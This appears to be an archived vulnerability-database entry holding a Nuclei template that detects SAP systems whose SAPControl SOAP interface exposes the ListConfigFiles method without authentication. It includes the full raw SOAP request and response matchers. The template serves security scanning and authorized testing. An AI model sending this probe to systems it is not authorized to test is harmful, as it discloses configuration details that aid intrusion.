---
title: 'sap-listconfigfiles-disclosure: SAPControl ListConfigFiles - Disclosure'
cve: ''
severity: 中危
type: ''
vendor: ''
product: SAPControl ListConfigFiles
published: '2026-02-24'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/sap/sap-listconfigfiles-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/u1VIVMVlGwzxJmQIlvnfaRM7CG_W7foKlSVN8MlWUOXB67wU3Zth5cPbP9uuUViZOpNdITrbIDXAMhLLW17R9EDuydOx-U_dFbfGjgquhNr7RQ
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/sap/sap-listconfigfiles-disclosure.yaml
- https://pentest-tools.com/vulnerabilities-exploits/sapcontrol-listconfigfiles-disclosure_28816
- https://s4e.io/tools/sapcontrol-listconfigfiles-disclosure-4409
- https://github.com/l4rm4nd/SAP-Nuclei-Templates
- https://pentest-tools.com/vulnerabilities-exploits/sapcontrol-read-defaultpfl-disclosure_28824
- https://s4e.io/tools/sapcontrol-read-defaultpfl-disclosure-detection-scanner
---

# sap-listconfigfiles-disclosure: SAPControl ListConfigFiles - Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/u1VIVMVlGwzxJmQIlvnfaRM7CG_W7foKlSVN8MlWUOXB67wU3Zth5cPbP9uuUViZOpNdITrbIDXAMhLLW17R9EDuydOx-U_dFbfGjgquhNr7RQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：SAPControl ListConfigFiles
- **收录日期**：2026-02-24
- **PoC 状态**：Public

## 描述

Detected SAP systems where the SAP Start Service (sapstartsrv) SAPControl SOAP interface exposes the ListConfigFiles web method without authentication.

## PoC

```yaml
id: sap-listconfigfiles-disclosure

info:
  name: SAPControl ListConfigFiles - Disclosure
  author: LRVT,l4rm4nd
  severity: medium
  description: |
    Detected SAP systems where the SAP Start Service (sapstartsrv) SAPControl SOAP interface exposes the ListConfigFiles web method without authentication.
  reference:
    - https://itsiti.com/csmon/
    - https://cloud.ibm.com/docs/sap?topic=sap-monitoring-prereqs
    - https://help.sap.com/docs/SUPPORT_CONTENT/si/3362959700.html
  metadata:
    max-request: 1
  tags: misconfig,sap,sapcontrol,soap,config,disclosure

http:
  - raw:
      - |
        POST / HTTP/1.1
        Host: {{Hostname}}
        Content-Type: text/xml; charset=UTF-8
        SOAPAction: '""'

        <?xml version="1.0" encoding="utf-8"?>
        <SOAP-ENV:Envelope xmlns:SOAP-ENV="http://schemas.xmlsoap.org/soap/envelope/">
          <SOAP-ENV:Header>
            <sapsess:Session xmlns:sapsess="http://www.sap.com/webas/630/soap/features/session/">
              <enableSession>true</enableSession>
            </sapsess:Session>
          </SOAP-ENV:Header>
          <SOAP-ENV:Body>
            <ns1:ListConfigFiles xmlns:ns1="urn:SAPControl"/>
          </SOAP-ENV:Body>
        </SOAP-ENV:Envelope>

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "ListConfigFilesResponse"
          - "<configfiles>"
        condition: and

      - type: status
        status:
          - 200
# digest: 490a0046304402206d3a5fb3c18039f2fce19e2b0e5743f34a0c3570a4bd64a3da05f456bcc2fea502205b7eef22b7f753b862c2e55186572cd04e006347d65d1a0d456c5ac6c0511d6d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_sap-listconfigfiles-disclosure-sapcontrol-listconfigfiles-disclosure.yaml`](../../pocs/2026/2026_sap-listconfigfiles-disclosure-sapcontrol-listconfigfiles-disclosure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/sap/sap-listconfigfiles-disclosure.yaml
- https://pentest-tools.com/vulnerabilities-exploits/sapcontrol-listconfigfiles-disclosure_28816
- https://s4e.io/tools/sapcontrol-listconfigfiles-disclosure-4409
- https://github.com/l4rm4nd/SAP-Nuclei-Templates
- https://pentest-tools.com/vulnerabilities-exploits/sapcontrol-read-defaultpfl-disclosure_28824
- https://s4e.io/tools/sapcontrol-read-defaultpfl-disclosure-detection-scanner
